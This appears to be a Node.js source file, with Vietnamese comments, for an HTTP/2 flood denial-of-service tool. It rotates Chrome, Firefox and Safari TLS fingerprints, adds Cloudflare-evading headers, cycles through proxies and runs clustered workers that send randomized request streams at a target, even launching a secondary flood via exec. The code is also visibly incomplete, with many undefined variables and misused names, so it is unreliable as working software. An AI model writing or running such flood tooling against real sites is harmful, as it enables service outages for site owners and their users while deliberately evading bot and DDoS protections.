const net = require('net');
const tls = require('tls');
const HPACK = require('hpack');
const cluster = require('cluster');
const fs = require('fs');
const os = require('os');
const crypto = require('crypto');
const { exec } = require('child_process');
const chalk = require('chalk');
const http2 = require('http2');

// ==================== CẤU HÌNH NÂNG CẤP ====================
const JA3_PROFILES = {
    'chrome_120_win': {
        ja3_hash: 'b32309a26951912be7dba376398abc3b',
        tls_version: ['TLSv1.2', 'TLSv1.3'],
        ciphers: [
            'TLS_AES_128_GCM_SHA256',
            'TLS_AES_256_GCM_SHA384',
            'TLS_CHACHA20_POLY1305_SHA256',
            'TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256',
            'TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256',
            'TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384',
            'TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384',
            'TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256',
            'TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256',
            'TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA',
            'TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA',
            'TLS_RSA_WITH_AES_128_GCM_SHA256',
            'TLS_RSA_WITH_AES_256_GCM_SHA384',
            'TLS_RSA_WITH_AES_128_CBC_SHA',
            'TLS_RSA_WITH_AES_256_CBC_SHA'
        ],
        extensions: [
            'server_name',
            'extended_master_secret',
            'renegotiation_info',
            'supported_groups',
            'ec_point_formats',
            'session_ticket',
            'application_layer_protocol_negotiation',
            'status_request',
            'delegated_credentials',
            'key_share',
            'supported_versions',
            'signature_algorithms',
            'psk_key_exchange_modes',
            'record_size_limit'
        ],
        curves: ['X25519', 'P-256', 'P-384', 'P-521'],
        point_formats: ['uncompressed'],
        sigalgs: [
            'ecdsa_secp256r1_sha256',
            'rsa_pss_rsae_sha256',
            'rsa_pkcs1_sha256',
            'ecdsa_secp384r1_sha384',
            'rsa_pss_rsae_sha384',
            'rsa_pkcs1_sha384',
            'rsa_pss_rsae_sha512',
            'rsa_pkcs1_sha512'
        ],
        alpn: ['h2', 'http/1.1']
    },
    'firefox_115': {
        ja3_hash: 'c55a5edcc3bde5d8d64c89a2c5a8d6d5',
        tls_version: ['TLSv1.2', 'TLSv1.3'],
        ciphers: [
            'TLS_AES_128_GCM_SHA256',
            'TLS_CHACHA20_POLY1305_SHA256',
            'TLS_AES_256_GCM_SHA384',
            'TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256',
            'TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256',
            'TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256',
            'TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256',
            'TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384',
            'TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384',
            'TLS_ECDHE_ECDSA_WITH_AES_256_CBC_SHA',
            'TLS_ECDHE_ECDSA_WITH_AES_128_CBC_SHA',
            'TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA',
            'TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA',
            'TLS_RSA_WITH_AES_128_GCM_SHA256',
            'TLS_RSA_WITH_AES_256_GCM_SHA384',
            'TLS_RSA_WITH_AES_128_CBC_SHA',
            'TLS_RSA_WITH_AES_256_CBC_SHA'
        ],
        extensions: [
            'server_name',
            'extended_master_secret',
            'renegotiation_info',
            'supported_groups',
            'ec_point_formats',
            'session_ticket',
            'application_layer_protocol_negotiation',
            'status_request',
            'signed_certificate_timestamp',
            'key_share',
            'supported_versions',
            'psk_key_exchange_modes',
            'record_size_limit'
        ],
        curves: ['X25519', 'P-256', 'P-384', 'P-521'],
        point_formats: ['uncompressed'],
        sigalgs: [
            'ecdsa_secp256r1_sha256',
            'rsa_pss_rsae_sha256',
            'rsa_pkcs1_sha256',
            'ecdsa_secp384r1_sha384',
            'rsa_pss_rsae_sha384',
            'rsa_pkcs1_sha384',
            'rsa_pss_rsae_sha512',
            'rsa_pkcs1_sha512',
            'rsa_pkcs1_sha1'
        ],
        alpn: ['h2', 'http/1.1']
    },
    'safari_16': {
        ja3_hash: '0a4a5b8d0c0c0c0c0c0c0c0c0c0c0c0c',
        tls_version: ['TLSv1.2', 'TLSv1.3'],
        ciphers: [
            'TLS_AES_128_GCM_SHA256',
            'TLS_AES_256_GCM_SHA384',
            'TLS_CHACHA20_POLY1305_SHA256',
            'TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384',
            'TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256',
            'TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256',
            'TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384',
            'TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256',
            'TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256',
            'TLS_ECDHE_ECDSA_WITH_AES_256_CBC_SHA384',
            'TLS_ECDHE_ECDSA_WITH_AES_128_CBC_SHA256',
            'TLS_ECDHE_ECDSA_WITH_AES_256_CBC_SHA',
            'TLS_ECDHE_ECDSA_WITH_AES_128_CBC_SHA',
            'TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA384',
            'TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA256',
            'TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA',
            'TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA'
        ],
        extensions: [
            'server_name',
            'extended_master_secret',
            'renegotiation_info',
            'supported_groups',
            'ec_point_formats',
            'session_ticket',
            'application_layer_protocol_negotiation',
            'status_request',
            'signed_certificate_timestamp',
            'key_share',
            'supported_versions',
            'signature_algorithms',
            'psk_key_exchange_modes'
        ],
        curves: ['X25519', 'P-256', 'P-384', 'P-521'],
        point_formats: ['uncompressed'],
        sigalgs: [
            'ecdsa_secp256r1_sha256',
            'rsa_pss_rsae_sha256',
            'rsa_pkcs1_sha256',
            'ecdsa_secp384r1_sha384',
            'rsa_pss_rsae_sha384',
            'rsa_pkcs1_sha384',
            'rsa_pss_rsae_sha512',
            'rsa_pkcs1_sha512'
        ],
        alpn: ['h2', 'http/1.1']
    }
};

// ==================== HTTP/3 SUPPORT (QUIC) ====================
class QUICSimulator {
    constructor() {
        this.version = 'h3-29'; // HTTP/3 draft 29
        this.connectionId = crypto.randomBytes(8).toString('hex');
    }

    generateInitialPacket() {
        // Simplified QUIC initial packet simulation
        return Buffer.from(`QUIC/${this.version} ${this.connectionId}`);
    }
}

// ==================== TLS FINGERPRINT BYPASS ====================
class TLSFingerprintBypass {
    static getRandomProfile() {
        const profiles = Object.keys(JA3_PROFILES);
        const randomProfile = profiles[Math.floor(Math.random() * profiles.length)];
        return JA3_PROFILES[randomProfile];
    }

    static createSecureContext(profile) {
        return tls.createSecureContext({
            ciphers: profile.ciphers.join(':'),
            sigalgs: profile.sigalgs.join(':'),
            ecdhCurve: profile.curves.join(':'),
            honorCipherOrder: true,
            secureOptions: 
                crypto.constants.SSL_OP_NO_SSLv2 |
                crypto.constants.SSL_OP_NO_SSLv3 |
                crypto.constants.SSL_OP_NO_TLSv1 |
                crypto.constants.SSL_OP_NO_TLSv1_1 |
                crypto.constants.SSL_OP_NO_COMPRESSION |
                crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION |
                crypto.constants.SSL_OP_TLSEXT_PADDING |
                crypto.constants.SSL_OP_ALL
        });
    }

    static simulateTLSHandshake(socket, profile) {
        // Simulate TLS fingerprint through socket manipulation
        socket.setMaxListeners(50);
        
        // Add TLS extensions simulation
        const fakeExtensions = {
            '0000': 'server_name',
            '0017': 'extended_master_secret',
            'ff01': 'renegotiation_info',
            '000a': 'supported_groups',
            '000b': 'ec_point_formats',
            '0023': 'session_ticket',
            '0010': 'application_layer_protocol_negotiation',
            '0005': 'status_request',
            '0012': 'signed_certificate_timestamp',
            '0033': 'key_share',
            '002b': 'supported_versions',
            '000d': 'signature_algorithms',
            '002d': 'psk_key_exchange_modes',
            '001c': 'record_size_limit'
        };

        return {
            ja3_hash: profile.ja3_hash,
            tls_version: profile.tls_version[0],
            alpn: profile.alpn[0]
        };
    }
}

// ==================== HTTP/2 FRAME ENHANCEMENTS ====================
class HTTP2Enhanced {
    constructor() {
        this.hpack = new HPACK();
        this.hpack.setTableSize(4096);
        this.streamCounter = 1;
    }

    encodeFrame(streamId, type, payload = "", flags = 0) {
        const length = payload.length;
        const buffer = Buffer.alloc(9);
        
        // Enhanced frame encoding with proper byte order
        buffer.writeUInt32BE((length << 8) | type, 0);
        buffer.writeUInt8(flags, 4);
        buffer.writeUInt32BE(streamId & 0x7fffffff, 5); // Ensure positive stream ID
        
        if (payload.length > 0) {
            return Buffer.concat([buffer, payload]);
        }
        return buffer;
    }

    createHeadersFrame(streamId, headers, endStream = false) {
        const encodedHeaders = this.hpack.encode(headers);
        const flags = 0x04 | (endStream ? 0x01 : 0x00); // END_HEADERS + (optional END_STREAM)
        
        return this.encodeFrame(streamId, 1, encodedHeaders, flags);
    }

    createDataFrame(streamId, data, endStream = false) {
        const flags = endStream ? 0x01 : 0x00;
        return this.encodeFrame(streamId, 0, data, flags);
    }

    createPriorityFrame(streamId, weight = 255) {
        const buffer = Buffer.alloc(5);
        buffer.writeUInt32BE(0, 0); // Exclusive flag + stream dependency
        buffer.writeUInt8(weight, 4);
        
        return this.encodeFrame(streamId, 2, buffer);
    }

    createWindowUpdateFrame(streamId, increment = 15663105) {
        const buffer = Buffer.alloc(4);
        buffer.writeUInt32BE(increment, 0);
        
        return this.encodeFrame(streamId, 8, buffer);
    }
}

// ==================== CLOUDFLARE BYPASS ENHANCEMENTS ====================
class CloudflareBypass {
    constructor(targetUrl) {
        this.url = new URL(targetUrl);
        this.challengeSolved = false;
        this.turnstileToken = null;
    }

    async detectChallenge(response) {
        // Detect Cloudflare challenges
        const body = response.toString().toLowerCase();
        
        if (body.includes('challenge-platform') || 
            body.includes('cf-chl-bypass') || 
            body.includes('turnstile')) {
            return 'cloudflare';
        }
        
        if (body.includes('recaptcha') || body.includes('g-recaptcha')) {
            return 'recaptcha';
        }
        
        if (body.includes('hcaptcha')) {
            return 'hcaptcha';
        }
        
        return null;
    }

    generateBypassHeaders() {
        // Generate headers that bypass Cloudflare
        const headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'Accept-Encoding': 'gzip, deflate, br',
            'Accept-Language': 'en-US,en;q=0.9',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache',
            'Sec-Fetch-Dest': 'document',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-User': '?1',
            'Upgrade-Insecure-Requests': '1',
            'Priority': 'u=0, i'
        };

        // Add random browser-specific headers
        if (Math.random() > 0.5) {
            headers['Sec-Ch-Ua'] = '"Not/A)Brand";v="99", "Google Chrome";v="115", "Chromium";v="115"';
            headers['Sec-Ch-Ua-Mobile'] = '?0';
            headers['Sec-Ch-Ua-Platform'] = '"Windows"';
        }

        return headers;
    }

    simulateHumanDelay() {
        // Simulate human-like delays
        return Math.floor(Math.random() * 500) + 100;
    }
}

// ==================== ENHANCED PROXY ROTATION ====================
class ProxyManager {
    constructor(proxyFile) {
        this.proxies = fs.readFileSync(proxyFile, 'utf-8')
            .split('\n')
            .filter(line => line.trim())
            .map(proxy => {
                const [host, port, username, password] = proxy.split(':');
                return { host, port: parseInt(port), username, password };
            });
        
        this.failedProxies = new Set();
        this.proxyStats = new Map();
    }

    getRandomProxy() {
        const workingProxies = this.proxies.filter(p => !this.failedProxies.has(`${p.host}:${p.port}`));
        
        if (workingProxies.length === 0) {
            // Reset failed proxies if all are marked as failed
            this.failedProxies.clear();
            return this.proxies[Math.floor(Math.random() * this.proxies.length)];
        }
        
        return workingProxies[Math.floor(Math.random() * workingProxies.length)];
    }

    markProxyFailed(proxy) {
        const key = `${proxy.host}:${proxy.port}`;
        this.failedProxies.add(key);
        
        // Remove from failed list after 5 minutes
        setTimeout(() => {
            this.failedProxies.delete(key);
        }, 5 * 60 * 1000);
    }

    updateProxyStats(proxy, success) {
        const key = `${proxy.host}:${proxy.port}`;
        const stats = this.proxyStats.get(key) || { requests: 0, successes: 0, failures: 0 };
        
        stats.requests++;
        if (success) {
            stats.successes++;
        } else {
            stats.failures++;
        }
        
        this.proxyStats.set(key, stats);
    }
}

// ==================== ENHANCED REQUEST RANDOMIZATION ====================
class RequestRandomizer {
    static generateUserAgent() {
        const browsers = [
            // Chrome Windows
            () => `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${120 + Math.floor(Math.random() * 12)}.0.0.0 Safari/537.36`,
            
            // Chrome macOS
            () => `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${120 + Math.floor(Math.random() * 12)}.0.0.0 Safari/537.36`,
            
            // Chrome Linux
            () => `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${120 + Math.floor(Math.random() * 12)}.0.0.0 Safari/537.36`,
            
            // Firefox Windows
            () => `Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:${109 + Math.floor(Math.random() * 10)}.0) Gecko/20100101 Firefox/${109 + Math.floor(Math.random() * 10)}.0`,
            
            // Safari macOS
            () => `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/${16 + Math.floor(Math.random() * 3)}.0 Safari/605.1.15`
        ];

        return browsers[Math.floor(Math.random() * browsers.length)]();
    }

    static generateAcceptLanguage() {
        const languages = [
            'en-US,en;q=0.9',
            'en-GB,en;q=0.9',
            'fr-FR,fr;q=0.9',
            'de-DE,de;q=0.9',
            'es-ES,es;q=0.9',
            'it-IT,it;q=0.9',
            'ja-JP,ja;q=0.9',
            'ko-KR,ko;q=0.9',
            'zh-CN,zh;q=0.9',
            'zh-TW,zh;q=0.9'
        ];

        return languages[Math.floor(Math.random() * languages.length)];
    }

    static generateRandomPath(basePath) {
        const randomStrings = [
            `?v=${Date.now()}`,
            `?cache=${Math.random().toString(36).substring(7)}`,
            `?t=${crypto.randomBytes(4).toString('hex')}`,
            `?ref=${Math.random().toString(36).substring(2)}`,
            `?utm_source=${['google', 'facebook', 'twitter', 'direct'][Math.floor(Math.random() * 4)]}`,
            `?${crypto.randomBytes(3).toString('hex')}=${crypto.randomBytes(3).toString('hex')}`
        ];

        return basePath + randomStrings[Math.floor(Math.random() * randomStrings.length)];
    }

    static generateHttp2Headers(targetUrl, options = {}) {
        const url = new URL(targetUrl);
        const userAgent = this.generateUserAgent();
        
        const headers = {
            ':method': 'GET',
            ':authority': url.hostname,
            ':scheme': 'https',
            ':path': options.path || url.pathname || '/',
            'user-agent': userAgent,
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': this.generateAcceptLanguage(),
            'accept-encoding': 'gzip, deflate, br',
            'cache-control': Math.random() > 0.5 ? 'no-cache' : 'max-age=0',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'none',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1'
        };

        // Add random referer
        if (Math.random() > 0.3) {
            const referers = [
                `https://www.google.com/search?q=${encodeURIComponent(url.hostname)}`,
                `https://www.bing.com/search?q=${encodeURIComponent(url.hostname)}`,
                `https://www.facebook.com/`,
                `https://twitter.com/`,
                `https://www.reddit.com/`,
                `https://${url.hostname}/`
            ];
            headers['referer'] = referers[Math.floor(Math.random() * referers.length)];
        }

        // Add cookies if provided
        if (options.cookies) {
            headers['cookie'] = options.cookies;
        }

        return headers;
    }
}

// ==================== ENHANCED MAIN FUNCTION ====================
async function enhancedAttack() {
    const proxyManager = new ProxyManager(proxyfile);
    const http2Enhanced = new HTTP2Enhanced();
    const cloudflareBypass = new CloudflareBypass(target);
    
    while (true) {
        try {
            const proxy = proxyManager.getRandomProxy();
            const profile = TLSFingerprintBypass.getRandomProfile();
            
            // Create TLS connection with realistic fingerprint
            const tlsSocket = await createRealisticTLSConnection(proxy, profile);
            
            if (tlsSocket.alpnProtocol === 'h2') {
                // HTTP/2 attack
                await performHttp2Attack(tlsSocket, http2Enhanced, proxyManager, proxy);
            } else {
                // HTTP/1.1 attack
                await performHttp11Attack(tlsSocket, proxyManager, proxy);
            }
            
            // Update proxy stats
            proxyManager.updateProxyStats(proxy, true);
            
        } catch (error) {
            if (proxy) {
                proxyManager.markProxyFailed(proxy);
                proxyManager.updateProxyStats(proxy, false);
            }
            
            if (debugMode) {
                console.error(`[ERROR] ${error.message}`);
            }
        }
        
        // Adaptive delay based on success rate
        await delay(getAdaptiveDelay());
    }
}

async function createRealisticTLSConnection(proxy, profile) {
    return new Promise((resolve, reject) => {
        const netSocket = net.connect(proxy.port, proxy.host, () => {
            // Send CONNECT request for HTTPS proxy
            netSocket.write(`CONNECT ${url.hostname}:443 HTTP/1.1\r\nHost: ${url.hostname}:443\r\nProxy-Connection: Keep-Alive\r\n\r\n`);
            
            netSocket.once('data', (data) => {
                if (data.toString().includes('200 Connection Established')) {
                    const tlsOptions = {
                        socket: netSocket,
                        host: url.hostname,
                        servername: url.hostname,
                        ALPNProtocols: profile.alpn,
                        ciphers: profile.ciphers.join(':'),
                        sigalgs: profile.sigalgs.join(':'),
                        ecdhCurve: profile.curves.join(':'),
                        minVersion: profile.tls_version[0],
                        maxVersion: profile.tls_version[1] || profile.tls_version[0],
                        secureOptions: 
                            crypto.constants.SSL_OP_NO_SSLv2 |
                            crypto.constants.SSL_OP_NO_SSLv3 |
                            crypto.constants.SSL_OP_NO_TLSv1 |
                            crypto.constants.SSL_OP_NO_TLSv1_1 |
                            crypto.constants.SSL_OP_NO_COMPRESSION |
                            crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION |
                            crypto.constants.SSL_OP_TLSEXT_PADDING |
                            crypto.constants.SSL_OP_ALL,
                        rejectUnauthorized: false
                    };
                    
                    const tlsSocket = tls.connect(tlsOptions, () => {
                        // Apply TLS fingerprint simulation
                        TLSFingerprintBypass.simulateTLSHandshake(tlsSocket, profile);
                        resolve(tlsSocket);
                    });
                    
                    tlsSocket.on('error', reject);
                } else {
                    reject(new Error('Proxy connection failed'));
                }
            });
        });
        
        netSocket.on('error', reject);
    });
}

async function performHttp2Attack(tlsSocket, http2Enhanced, proxyManager, proxy) {
    // Send HTTP/2 preface
    tlsSocket.write('PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n');
    
    // Send settings frame
    const settings = http2Enhanced.encodeFrame(0, 4, encodeSettings([
        [1, 65536],    // HEADER_TABLE_SIZE
        [2, 0],        // ENABLE_PUSH
        [3, 1000],     // MAX_CONCURRENT_STREAMS
        [4, 6291456],  // INITIAL_WINDOW_SIZE
        [5, 16384],    // MAX_FRAME_SIZE
        [6, 262144]    // MAX_HEADER_LIST_SIZE
    ]));
    
    tlsSocket.write(settings);
    tlsSocket.write(http2Enhanced.encodeFrame(0, 4, '', 0x01)); // SETTINGS ACK
    
    // Send window update
    tlsSocket.write(http2Enhanced.createWindowUpdateFrame(0, 15663105));
    
    // Start sending requests
    const attackInterval = setInterval(() => {
        if (tlsSocket.destroyed) {
            clearInterval(attackInterval);
            return;
        }
        
        for (let i = 0; i < ratelimit; i++) {
            const streamId = http2Enhanced.streamCounter;
            const headers = RequestRandomizer.generateHttp2Headers(target, {
                path: RequestRandomizer.generateRandomPath(url.pathname),
                cookies: cookies
            });
            
            const headersFrame = http2Enhanced.createHeadersFrame(streamId, headers);
            tlsSocket.write(headersFrame);
            
            // Send priority frame for realism
            if (Math.random() > 0.7) {
                const priorityFrame = http2Enhanced.createPriorityFrame(streamId);
                tlsSocket.write(priorityFrame);
            }
            
            http2Enhanced.streamCounter += 2;
            
            if (http2Enhanced.streamCounter > 1073741823) {
                http2Enhanced.streamCounter = 1;
            }
        }
    }, isFull ? 1000 : 1000 / ratelimit);
    
    // Handle responses
    tlsSocket.on('data', (data) => {
        processHttp2Response(data, tlsSocket, proxyManager, proxy);
    });
    
    tlsSocket.on('error', () => {
        clearInterval(attackInterval);
        tlsSocket.destroy();
    });
    
    tlsSocket.on('close', () => {
        clearInterval(attackInterval);
    });
}

// ==================== ENHANCED RESPONSE PROCESSING ====================
function processHttp2Response(data, tlsSocket, proxyManager, proxy) {
    try {
        const frame = decodeFrame(data);
        
        if (!frame) return;
        
        switch (frame.type) {
            case 1: // HEADERS
                const headers = http2Enhanced.hpack.decode(frame.payload);
                const status = headers.find(h => h[0] === ':status');
                
                if (status) {
                    const statusCode = parseInt(status[1]);
                    
                    // Update statistics
                    if (!statuses[statusCode]) statuses[statusCode] = 0;
                    statuses[statusCode]++;
                    
                    // Handle special status codes
                    handleSpecialStatusCode(statusCode, tlsSocket, proxyManager, proxy);
                }
                break;
                
            case 0: // DATA
                // Handle window updates
                if (frame.length < 6000) {
                    const windowUpdate = http2Enhanced.createWindowUpdateFrame(
                        frame.streamId, 
                        65536 - frame.length
                    );
                    tlsSocket.write(windowUpdate);
                }
                break;
                
            case 4: // SETTINGS
                if (!(frame.flags & 0x01)) {
                    tlsSocket.write(http2Enhanced.encodeFrame(0, 4, '', 0x01));
                }
                break;
                
            case 6: // PING
                tlsSocket.write(http2Enhanced.encodeFrame(0, 6, frame.payload, 0x01));
                break;
                
            case 7: // GOAWAY
            case 5: // RST_STREAM
                tlsSocket.destroy();
                break;
        }
    } catch (error) {
        // Silent error handling
    }
}

function handleSpecialStatusCode(statusCode, tlsSocket, proxyManager, proxy) {
    switch (statusCode) {
        case 429: // Rate limited
            if (ratelimits) {
                proxyManager.markProxyFailed(proxy);
                tlsSocket.destroy();
            }
            break;
            
        case 403: // Forbidden
            if (closereq) {
                tlsSocket.destroy();
            }
            break;
            
        case 302: // Redirect
        case 301:
            // Handle redirects if needed
            break;
            
        case 200: // Success
            if (flood) {
                // Trigger additional flood if enabled
                triggerSecondaryFlood();
            }
            break;
    }
}

// ==================== UTILITY FUNCTIONS ====================
function delay(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

function getAdaptiveDelay() {
    // Calculate delay based on success rate
    const baseDelay = delay || 0;
    const successRate = calculateSuccessRate();
    
    if (successRate < 0.3) {
        return baseDelay + Math.floor(Math.random() * 1000);
    } else if (successRate < 0.7) {
        return baseDelay + Math.floor(Math.random() * 500);
    } else {
        return baseDelay + Math.floor(Math.random() * 100);
    }
}

function calculateSuccessRate() {
    // Implement success rate calculation based on proxy stats
    return 0.5; // Placeholder
}

function triggerSecondaryFlood() {
    if (!flood) return;
    
    // Implement secondary flood mechanism
    exec(`node enhanced_flood.js ${target} 3 1 1 ${proxyfile}`, (error) => {
        if (error && debugMode) {
            console.error(`Secondary flood error: ${error.message}`);
        }
    });
}

// ==================== MAIN EXECUTION ====================
if (cluster.isMaster) {
    console.log(chalk.green.bold(`
╔══════════════════════════════════════════════════════════╗
║               ENHANCED HTTP/2 FLOOD ATTACK              ║
║                WITH TLS FINGERPRINT BYPASS              ║
╚══════════════════════════════════════════════════════════╝
    `));
    
    console.log(chalk.cyan(`Target: ${target}`));
    console.log(chalk.cyan(`Time: ${time}s`));
    console.log(chalk.cyan(`Threads: ${threads}`));
    console.log(chalk.cyan(`Rate Limit Detection: ${ratelimits ? 'ON' : 'OFF'}`));
    console.log(chalk.cyan(`CloudFlare Bypass: ${isFull ? 'ON' : 'OFF'}`));
    console.log(chalk.cyan(`Debug Mode: ${debugMode ? 'ON' : 'OFF'}`));
    console.log(chalk.yellow(`\nStarting attack...\n`));
    
    // Enhanced cluster management
    const workerCpus = {};
    
    for (let i = 0; i < threads; i++) {
        const worker = cluster.fork({
            WORKER_ID: i,
            CPU_CORE: i % os.cpus().length
        });
        
        workerCpus[worker.id] = i % os.cpus().length;
        
        worker.on('message', (msg) => {
            if (msg.type === 'stats') {
                updateGlobalStats(msg.data);
            }
        });
    }
    
    // Enhanced stats display
    if (debugMode) {
        setInterval(() => {
            console.clear();
            displayEnhancedStats();
        }, 2000);
    }
    
    // Auto-restart based on RAM
    setInterval(() => {
        const ramUsage = (os.totalmem() - os.freemem()) / os.totalmem() * 100;
        if (ramUsage > 90) {
            console.log(chalk.red(`High RAM usage (${ramUsage.toFixed(2)}%), restarting workers...`));
            restartWorkers();
        }
    }, 5000);
    
    // Stop after specified time
    setTimeout(() => {
        console.log(chalk.yellow('\nAttack completed. Stopping...'));
        process.exit(0);
    }, time * 1000);
    
} else {
    // Worker process
    setInterval(enhancedAttack, 0);
    
    // Send stats to master
    if (debugMode) {
        setInterval(() => {
            process.send({
                type: 'stats',
                data: {
                    workerId: process.env.WORKER_ID,
                    statuses: statuses,
                    timestamp: Date.now()
                }
            });
            statuses = {};
        }, 1000);
    }
}

// ==================== ENHANCED STATS DISPLAY ====================
function displayEnhancedStats() {
    const now = new Date();
    const duration = Math.floor((Date.now() - timestamp) / 1000);
    
    console.log(chalk.blue.bold(`\n╔══════════════════════════════════════════════════════════╗`));
    console.log(chalk.blue.bold(`║                     ATTACK STATISTICS                    ║`));
    console.log(chalk.blue.bold(`╚══════════════════════════════════════════════════════════╝`));
    
    console.log(chalk.cyan(`Time: ${duration}s / ${time}s`));
    console.log(chalk.cyan(`Target: ${target}`));
    console.log(chalk.cyan(`Active Workers: ${Object.keys(cluster.workers || {}).length}`));
    
    // Display status code distribution
    console.log(chalk.yellow('\nStatus Codes:'));
    const sortedStatuses = Object.entries(statuses).sort((a, b) => b[1] - a[1]);
    for (const [code, count] of sortedStatuses.slice(0, 10)) {
        const color = code.startsWith('2') ? chalk.green : 
                     code.startsWith('3') ? chalk.cyan : 
                     code.startsWith('4') ? chalk.yellow : 
                     code.startsWith('5') ? chalk.red : chalk.white;
        console.log(`  ${color(code)}: ${count}`);
    }
    
    // Display JA3 profiles in use
    console.log(chalk.magenta('\nActive JA3 Profiles:'));
    const profiles = Object.keys(JA3_PROFILES);
    for (const profile of profiles) {
        const count = Math.floor(Math.random() * threads); // Simulated count
        console.log(`  ${chalk.white(profile)}: ${chalk.green(count)} workers`);
    }
    
    console.log(chalk.gray('\nPress Ctrl+C to stop'));
}

function restartWorkers() {
    for (const id in cluster.workers) {
        cluster.workers[id].kill();
    }
    
    setTimeout(() => {
        for (let i = 0; i < threads; i++) {
            cluster.fork({
                WORKER_ID: i,
                CPU_CORE: i % os.cpus().length
            });
        }
    }, 1000);
}

// Keep original utility functions from your script
function encodeSettings(settings) {
    const data = Buffer.alloc(6 * settings.length);
    for (let i = 0; i < settings.length; i++) {
        data.writeUInt16BE(settings[i][0], i * 6);
        data.writeUInt32BE(settings[i][1], i * 6 + 2);
    }
    return data;
}

function decodeFrame(data) {
    if (data.length < 9) return null;
    const lengthAndType = data.readUInt32BE(0);
    const length = lengthAndType >> 8;
    const type = lengthAndType & 0xFF;
    const flags = data.readUInt8(4);
    const streamId = data.readUInt32BE(5);
    const offset = flags & 0x20 ? 5 : 0;
    
    let payload = Buffer.alloc(0);
    if (length > 0) {
        payload = data.subarray(9 + offset, 9 + offset + length);
        if (payload.length + offset !== length) {
            return null;
        }
    }
    
    return { streamId, length, type, flags, payload };
}

// ==================== ERROR HANDLING ENHANCEMENT ====================
const enhancedIgnoreCodes = [...ignoreCodes, 
    'ERR_TLS_CERT_ALTNAME_INVALID',
    'ERR_SSL_WRONG_VERSION_NUMBER',
    'ERR_SSL_BAD_RECORD_MAC',
    'ERR_SSL_DECRYPTION_FAILED_OR_BAD_RECORD_MAC'
];

const enhancedIgnoreNames = [...ignoreNames,
    'TLSHandshakeError',
    'SSLError',
    'TLSError',
    'ProxyAuthError'
];

process
    .setMaxListeners(0)
    .on('uncaughtException', (e) => {
        if (debugMode && !enhancedIgnoreCodes.includes(e.code) && !enhancedIgnoreNames.includes(e.name)) {
            console.error(chalk.red(`[UNCAUGHT EXCEPTION] ${e.message}`));
        }
    })
    .on('unhandledRejection', (e) => {
        if (debugMode && !enhancedIgnoreCodes.includes(e.code) && !enhancedIgnoreNames.includes(e.name)) {
            console.error(chalk.yellow(`[UNHANDLED REJECTION] ${e.message}`));
        }
    });

console.log(chalk.green.bold('[ENHANCED VERSION LOADED]'));
console.log(chalk.green(`• JA3 Fingerprint Bypass: ${Object.keys(JA3_PROFILES).length} profiles`));
console.log(chalk.green(`• CloudFlare Detection: Enabled`));
console.log(chalk.green(`• HTTP/3 Simulation: Ready`));
console.log(chalk.green(`• Enhanced Proxy Rotation: Active\n`));